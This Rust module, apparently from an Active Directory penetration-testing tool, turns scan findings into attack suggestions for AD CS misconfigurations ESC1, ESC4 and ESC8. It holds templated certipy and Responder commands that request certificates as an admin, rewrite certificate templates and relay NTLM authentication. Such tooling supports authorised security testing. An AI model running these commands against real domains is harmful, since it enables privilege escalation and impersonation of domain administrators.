use super::*;

pub(super) fn append(
    result: &ScanResult,
    dc: &str,
    domain: &str,
    suggestions: &mut Vec<AttackSuggestion>,
) {
    // AD CS ESC1
    if let Some(ref adcs) = result.adcs {
        if !adcs.esc1.is_empty() {
            let f = &adcs.esc1[0];
            suggestions.push(AttackSuggestion {
                id:       "adcs-esc1",
                title:    "AD CS ESC1 - arbitrary certificate impersonation",
                severity: "CRITICAL",
                tool:     "certipy",
                command:  format!(
                    "certipy req -u user@{domain} -p pass -dc-ip {dc} -ca {ca} -template {tmpl} -upn admin@{domain}",
                    domain = domain, dc = dc,
                    ca = sh_quote(f.ca.as_deref().unwrap_or("<CA_NAME>")),
                    tmpl = sh_quote(&f.template)
                ),
                why:      format!("Template '{}' allows SAN specification + client auth EKU", f.template),
            });
        }
        if !adcs.esc4.is_empty() {
            let f = &adcs.esc4[0];
            suggestions.push(AttackSuggestion {
                id:       "adcs-esc4",
                title:    "AD CS ESC4 - write rights on certificate template",
                severity: "HIGH",
                tool:     "certipy",
                command:  format!(
                    "certipy template -u user@{domain} -p pass -dc-ip {dc} -template {tmpl} -save-old\n\
                     certipy req -u user@{domain} -p pass -dc-ip {dc} -ca '<CA>' -template {tmpl} -upn admin@{domain}",
                    domain = domain, dc = dc, tmpl = sh_quote(&f.template)
                ),
                why:      format!("Template '{}' has non-admin write ACE - modify to ESC1 then request cert as admin", f.template),
            });
        }
        if !adcs.esc8.is_empty() {
            let f = &adcs.esc8[0];
            suggestions.push(AttackSuggestion {
                id:       "adcs-esc8",
                title:    "AD CS ESC8 - NTLM relay to web enrollment",
                severity: "HIGH",
                tool:     "certipy + Responder",
                command:  format!(
                    "# Terminal 1: Responder -I eth0 -wd\n# Terminal 2:\ncertipy relay -ca {ca} -template Machine",
                    ca = sh_quote(f.ca.as_deref().unwrap_or("<CA_DNS>"))
                ),
                why:      "CA has HTTP web enrollment - relay NTLM auth to obtain a certificate".into(),
            });
        }
    }
}
